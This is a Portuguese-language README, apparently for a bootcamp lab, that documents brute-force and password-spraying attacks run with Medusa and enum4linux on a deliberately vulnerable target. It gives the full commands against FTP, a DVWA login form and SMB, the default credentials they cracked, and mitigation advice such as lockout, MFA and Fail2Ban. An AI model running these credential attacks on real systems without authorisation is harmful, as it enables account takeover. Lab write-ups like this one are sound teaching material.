# Ataque--Brute-force-Medusa-Desafio-DIO

Desafio-DIO

# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido para o bootcamp da DIO com o objetivo de compreender o funcionamento de ataques de força bruta, automação web e password spraying em ambiente controlado, além de propor medidas de defesa.

## Ambiente Utilizado
* **Virtualizador:** Oracle VM VirtualBox (Rede Host-Only)
* **Atacante:** Kali Linux (Ferramentas: Medusa e Enum4linux)
* **Alvo:** Metasploitable 2 (IP: `192.168.56.XXX`)

## Wordlists Criadas
Foram utilizados arquivos simples (`usuarios.txt` e `senhas.txt`) contendo credenciais comuns para validar a mecânica dos ataques.

## Cenários Executados

### 1. Força Bruta em FTP
* **Comando:** `medusa -h 192.168.56.XXX -U usuarios.txt -P senhas.txt -M ftp`
* **Resultado:** Acesso obtido com sucesso para as credenciais `msfadmin:msfadmin` e `postgres:postgres`.

### 2. Automação em Formulário Web (DVWA)
* **Comando:** `medusa -h 192.168.56.XXX -u admin -P senhas.txt -M web-form -m FORM:"/dvwa/vulnerabilities/brute/index.php" -m DENY-SIGNAL:"Username and/or password incorrect." -m FORM-DATA:"get?username=&password=&Login=Login" -m CUSTOM-HEADER: "Cookie: PHPSESSID=5d56e9d2c062ab3ec2c4830679446e76; security=low"`
* **Resultado:** Senha `password` descoberta para o usuário `admin`.

### 3. Enumeração e Password Spraying em SMB
* **Enumeração:** `enum4linux -U 192.168.56.XXX` (identificou usuários ativos no sistema).
* **Comando:** `medusa -h 192.168.56.XXX -U usuarios.txt -p msfadmin -M smbnt`
* **Resultado:** Acesso validado para `msfadmin:msfadmin`.

## Recomendações de Mitigação
* **Política de Senhas Fortes:** Exigir senhas longas, complexas e proibir senhas padrão de fábrica.
* **Bloqueio de Conta (Account Lockout):** Bloquear temporariamente o login após 3 a 5 tentativas falhas consecutivas.
* **Autenticação Multifator (MFA):** Exigir um segundo fator além da senha para validar o acesso.
* **Atraso Progressivo e CAPTCHA:** Implementar tempo de espera entre tentativas falhas e desafios CAPTCHA em formulários web.
* **Monitoramento e Firewall/IPS:** Utilizar ferramentas como o *Fail2Ban* para banir automaticamente IPs que realizam múltiplas requisições de autenticação em curto período.
